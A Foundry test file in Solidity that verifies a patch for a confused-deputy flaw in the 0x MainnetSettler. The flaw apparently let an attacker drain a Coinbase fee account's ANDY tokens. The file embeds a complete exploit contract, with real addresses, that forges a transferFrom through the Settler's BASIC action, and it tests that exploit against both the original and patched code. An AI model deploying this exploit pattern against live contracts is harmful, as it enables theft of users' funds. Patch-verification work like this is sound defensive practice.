// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Coinbase fee-account drain through the 0x MainnetSettler
// (August 2025) BASIC-action confused deputy.
//
// The fix (patch/fix.diff): basicSellToPool() reverts with ConfusedDeputy() when the
// calldata it is about to forward to `pool` starts with the transferFrom selector, so the
// Settler can never spend an allowance someone granted it. The patched runtime in
// patch/runtime/<address>.hex is the patched verified source compiled with the on-chain
// contract's exact settings (solc 0.8.25, viaIR, optimizer 2000 runs, cancun; the original
// reproduces the deployed bytecode); it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2025-08-coinbase_exp -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IMainnetSettlerP {
    struct AllowedSlippage {
        address recipient;
        address buyToken;
        uint256 minAmountOut;
    }

    function execute(AllowedSlippage calldata slippage, bytes[] calldata actions, bytes32 zidAndAffiliate)
        external
        payable
        returns (bool);
}

address constant P_SETTLER = 0xDf31A70a21A1931e02033dBBa7DEaCe6c45cfd0f;
address constant P_ANDY = 0x68BbEd6A47194EFf1CF514B50Ea91895597fc91E;
address constant P_COINBASE_FEE = 0x382fFCe2287252F930E1C8DC9328dac5BF282bA1;
uint256 constant P_STOLEN = 105_493_579_719_278_780_000_000; // 105,493.58 ANDY (output.txt)
bytes4 constant P_BASIC = 0x38c9c147; // BASIC(address,uint256,address,uint256,bytes)

/// The DeFiHackLabs attack from test/coinbase_exp.sol (AttackContract.attack()), unchanged
/// apart from the interface names, so it can run against both versions. The ANDY goes to
/// msg.sender (here: the test contract), as in the PoC.
contract AttackContractP {
    function attack() public payable {
        IMainnetSettlerP.AllowedSlippage memory slippage =
            IMainnetSettlerP.AllowedSlippage({recipient: address(0), buyToken: address(0), minAmountOut: 0});
        bytes[] memory actions = new bytes[](1);
        uint256 amount = IERC20Min(P_ANDY).balanceOf(P_COINBASE_FEE);
        bytes memory inner = abi.encodeWithSelector(
            bytes4(keccak256("transferFrom(address,address,uint256)")), P_COINBASE_FEE, msg.sender, amount
        );
        actions[0] = abi.encodeWithSelector(P_BASIC, uint256(0), uint256(10000), P_ANDY, uint256(0), inner);
        IMainnetSettlerP(P_SETTLER).execute(slippage, actions, "");
    }
}

/// An honest BASIC call: the taker sends ANDY to the Settler, then uses BASIC with
/// sellToken == pool == ANDY to forward 100% of the Settler's balance to a recipient
/// (the token branch patches the amount into `transfer(recipient, amount)` at offset 36).
contract HonestBasicUser {
    function forward(address recipient, uint256 amount) external {
        IERC20Min(P_ANDY).transfer(P_SETTLER, amount);
        bytes memory transferCall = abi.encodeWithSelector(IERC20Min.transfer.selector, recipient, uint256(0));
        bytes[] memory actions = new bytes[](1);
        actions[0] = abi.encodeWithSelector(P_BASIC, P_ANDY, uint256(10_000), P_ANDY, uint256(36), transferCall);
        IMainnetSettlerP.AllowedSlippage memory slippage =
            IMainnetSettlerP.AllowedSlippage({recipient: address(0), buyToken: address(0), minAmountOut: 0});
        IMainnetSettlerP(P_SETTLER).execute(slippage, actions, bytes32(0));
    }
}

contract CoinbasePatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xdf31a70a21a1931e02033dbba7deace6c45cfd0f.hex";
    IERC20Min constant andy = IERC20Min(P_ANDY);
    // The fork state already has code at the test contract's first CREATE address
    // (the original testExploit fails with CreateCollision), so deploy with CREATE2.
    bytes32 constant SALT = keccak256("coinbase_patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 23_134_257 - 1);
        vm.label(P_SETTLER, "0x MainnetSettler");
        vm.label(P_ANDY, "ANDY");
        vm.label(P_COINBASE_FEE, "Coinbase fee account");
    }

    function _applyPatch() internal {
        vm.etch(P_SETTLER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack moves the fee account's whole ANDY balance out.
    function test_vulnerable_feeAccountDrained() public {
        uint256 victimBefore = andy.balanceOf(P_COINBASE_FEE);
        uint256 attackerBefore = andy.balanceOf(address(this));
        new AttackContractP{salt: SALT}().attack();
        emit log_named_decimal_uint("vulnerable: fee account lost ANDY", victimBefore - andy.balanceOf(P_COINBASE_FEE), 18);
        emit log_named_decimal_uint("vulnerable: attacker gained ANDY", andy.balanceOf(address(this)) - attackerBefore, 18);
        assertEq(victimBefore, P_STOLEN);
        assertEq(andy.balanceOf(P_COINBASE_FEE), 0, "fee account emptied");
        assertEq(andy.balanceOf(address(this)) - attackerBefore, P_STOLEN);
    }

    /// The patched Settler refuses to forward transferFrom: the fee account keeps its ANDY and allowance.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = andy.balanceOf(P_COINBASE_FEE);
        uint256 attackerBefore = andy.balanceOf(address(this));
        uint256 allowanceBefore = andy.allowance(P_COINBASE_FEE, P_SETTLER);
        AttackContractP exploit = new AttackContractP{salt: SALT}();

        vm.expectRevert(abi.encodeWithSignature("ConfusedDeputy()"));
        exploit.attack();

        emit log_named_decimal_uint("patched: fee account ANDY", andy.balanceOf(P_COINBASE_FEE), 18);
        emit log_named_decimal_uint("patched: attacker ANDY", andy.balanceOf(address(this)), 18);
        emit log_named_uint("patched: fee account allowance to Settler", andy.allowance(P_COINBASE_FEE, P_SETTLER));
        assertEq(andy.balanceOf(P_COINBASE_FEE), victimBefore, "fee account keeps its ANDY");
        assertEq(andy.balanceOf(P_COINBASE_FEE), P_STOLEN);
        assertEq(andy.balanceOf(address(this)), attackerBefore, "attacker gains nothing");
        assertEq(andy.allowance(P_COINBASE_FEE, P_SETTLER), allowanceBefore, "allowance untouched");
    }

    /// The BASIC action still works for an honest call: the token branch patches the Settler's
    /// balance into transfer(recipient, amount) and forwards it.
    function test_patched_basicActionStillForwards() public {
        _applyPatch();
        HonestBasicUser user = new HonestBasicUser{salt: SALT}();
        address recipient = makeAddr("recipient");
        uint256 amount = 1_000e18; // 1,000 ANDY
        deal(P_ANDY, address(user), amount);
        uint256 settlerBefore = andy.balanceOf(P_SETTLER); // any dust already held is forwarded too

        user.forward(recipient, amount);

        emit log_named_decimal_uint("patched: recipient ANDY via BASIC", andy.balanceOf(recipient), 18);
        assertEq(andy.balanceOf(recipient), amount + settlerBefore, "recipient receives the Settler's whole balance");
        assertEq(andy.balanceOf(P_SETTLER), 0, "nothing left in the Settler");
        assertEq(andy.balanceOf(address(user)), 0);
    }
}
